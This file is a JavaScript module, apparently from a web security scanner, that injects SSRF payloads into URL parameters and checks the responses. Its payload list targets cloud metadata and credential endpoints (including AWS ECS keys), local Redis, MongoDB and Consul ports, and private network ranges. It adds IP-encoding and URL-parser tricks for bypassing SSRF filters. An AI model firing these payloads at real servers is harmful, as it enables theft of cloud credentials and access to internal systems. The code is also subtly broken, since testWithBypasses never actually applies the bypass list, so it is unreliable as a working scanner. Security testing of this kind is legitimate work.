/**
 * Reticle - SSRF (Server-Side Request Forgery) Testing Module
 * Tests parameters that accept URLs/hostnames for SSRF vulnerabilities.
 * Probes internal network, cloud metadata, and protocol handlers.
 */

const SSRFTesting = (() => {
  let _running = false;
  let _aborted = false;

  // Internal/metadata URLs to test
  const INTERNAL_TARGETS = [
    // Cloud metadata endpoints
    { url: "http://169.254.169.254/latest/meta-data/", name: "AWS Metadata", pattern: /ami-id|instance-id|iam/i },
    { url: "http://169.254.169.254/latest/user-data", name: "AWS User Data", pattern: /.{20,}/ },
    { url: "http://metadata.google.internal/computeMetadata/v1/", name: "GCP Metadata", pattern: /project|instance/i },
    { url: "http://169.254.169.254/metadata/instance?api-version=2021-02-01", name: "Azure Metadata", pattern: /compute|network/i },
    { url: "http://169.254.170.2/v2/credentials", name: "AWS ECS Credentials", pattern: /AccessKeyId|SecretAccessKey/i },

    // Localhost services
    { url: "http://127.0.0.1:80/", name: "Localhost HTTP", pattern: /<html|<!DOCTYPE/i },
    { url: "http://127.0.0.1:8080/", name: "Localhost 8080", pattern: /<html|<!DOCTYPE|{/i },
    { url: "http://127.0.0.1:3000/", name: "Localhost 3000", pattern: /.+/ },
    { url: "http://127.0.0.1:9200/", name: "Elasticsearch", pattern: /cluster_name|version/i },
    { url: "http://127.0.0.1:6379/", name: "Redis", pattern: /REDIS|ERR/i },
    { url: "http://127.0.0.1:27017/", name: "MongoDB", pattern: /MongoDB|ismaster/i },
    { url: "http://localhost:8500/v1/agent/self", name: "Consul", pattern: /Config|Member/i },

    // Internal network
    { url: "http://10.0.0.1/", name: "Internal 10.x", pattern: /<html|<!DOCTYPE/i },
    { url: "http://192.168.1.1/", name: "Internal 192.168.x", pattern: /<html|<!DOCTYPE/i },
    { url: "http://172.16.0.1/", name: "Internal 172.16.x", pattern: /<html|<!DOCTYPE/i },
  ];

  // Bypass techniques for SSRF filters
  const BYPASS_TECHNIQUES = [
    { transform: (url) => url, name: "Direct" },
    { transform: (url) => url.replace("127.0.0.1", "0x7f000001"), name: "Hex IP" },
    { transform: (url) => url.replace("127.0.0.1", "2130706433"), name: "Decimal IP" },
    { transform: (url) => url.replace("127.0.0.1", "0177.0.0.1"), name: "Octal IP" },
    { transform: (url) => url.replace("127.0.0.1", "127.1"), name: "Short IP" },
    { transform: (url) => url.replace("127.0.0.1", "[::1]"), name: "IPv6 loopback" },
    { transform: (url) => url.replace("127.0.0.1", "0.0.0.0"), name: "All-zeros" },
    { transform: (url) => url.replace("http://", "http://127.0.0.1@"), name: "Auth bypass" },
    { transform: (url) => url + "%00", name: "Null byte" },
    { transform: (url) => url.replace("http://", "http://127.0.0.1#@"), name: "Fragment trick" },
  ];

  // URL-accepting parameter names (heuristic)
  const URL_PARAM_INDICATORS = [
    "url", "uri", "link", "href", "src", "source", "dest", "destination",
    "redirect", "return", "next", "target", "path", "file", "page",
    "callback", "webhook", "proxy", "fetch", "load", "site", "domain",
    "host", "endpoint", "resource", "image", "img", "pdf", "document",
  ];

  /**
   * Test a parameter for SSRF by injecting internal URLs.
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      parameter: paramName,
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline
    const baseResp = await fetchBody(baseUrl);

    for (const target of INTERNAL_TARGETS) {
      if (_aborted) break;

      // Try direct and bypass techniques
      const techniques = options.bypassOnly ? BYPASS_TECHNIQUES : [BYPASS_TECHNIQUES[0]];

      for (const technique of techniques) {
        if (_aborted) break;

        const injectedUrl = technique.transform(target.url);
        const testUrl = new URL(baseUrl);
        testUrl.searchParams.set(paramName, injectedUrl);

        try {
          const resp = await fetch(testUrl.toString(), {
            credentials: "include",
            signal: AbortSignal.timeout(8000),
          });
          const body = await resp.text();

          const test = {
            target: target.name,
            injectedUrl,
            technique: technique.name,
            statusCode: resp.status,
            matched: false,
          };

          // Check if internal content is reflected in response
          if (target.pattern.test(body) && (!baseResp || !target.pattern.test(baseResp))) {
            test.matched = true;
            results.vulnerable = true;
            results.findings.push({
              severity: "critical",
              category: "Server-Side Request Forgery (SSRF)",
              title: `SSRF: ${target.name} accessible via parameter ${paramName}`,
              description: `The server fetched an internal resource (${target.name}) when provided with the URL. Technique: ${technique.name}`,
              url: baseUrl,
              evidence: `Parameter: ${paramName}\nInjected URL: ${injectedUrl}\nTarget: ${target.name}\nTechnique: ${technique.name}\nResponse matched expected pattern`,
              module: "ssrf",
            });
          }

          results.tests.push(test);
          if (test.matched) break; // Found with this technique, move to next target

        } catch (e) {}

        await sleep(150);
      }

      if (results.vulnerable && !options.exhaustive) break;
    }

    _running = false;
    return results;
  }

  /**
   * Detect which parameters in a URL might accept URLs (heuristic).
   */
  function detectUrlParams(url) {
    const urlObj = new URL(url);
    const candidates = [];

    urlObj.searchParams.forEach((value, key) => {
      const keyLower = key.toLowerCase();
      const isUrlLike = URL_PARAM_INDICATORS.some((indicator) => keyLower.includes(indicator));
      const valueIsUrl = /^https?:\/\//.test(value) || value.startsWith("/");

      if (isUrlLike || valueIsUrl) {
        candidates.push({ name: key, value, confidence: isUrlLike && valueIsUrl ? "high" : "medium" });
      }
    });

    return candidates;
  }

  /**
   * Test with SSRF filter bypass techniques.
   */
  async function testWithBypasses(baseUrl, paramName) {
    return testParameter(baseUrl, paramName, { bypassOnly: false, exhaustive: true });
  }

  async function fetchBody(url) {
    try {
      const resp = await fetch(url, { credentials: "include", signal: AbortSignal.timeout(8000) });
      return await resp.text();
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testParameter, testWithBypasses, detectUrlParams, isRunning, abort, URL_PARAM_INDICATORS };
})();
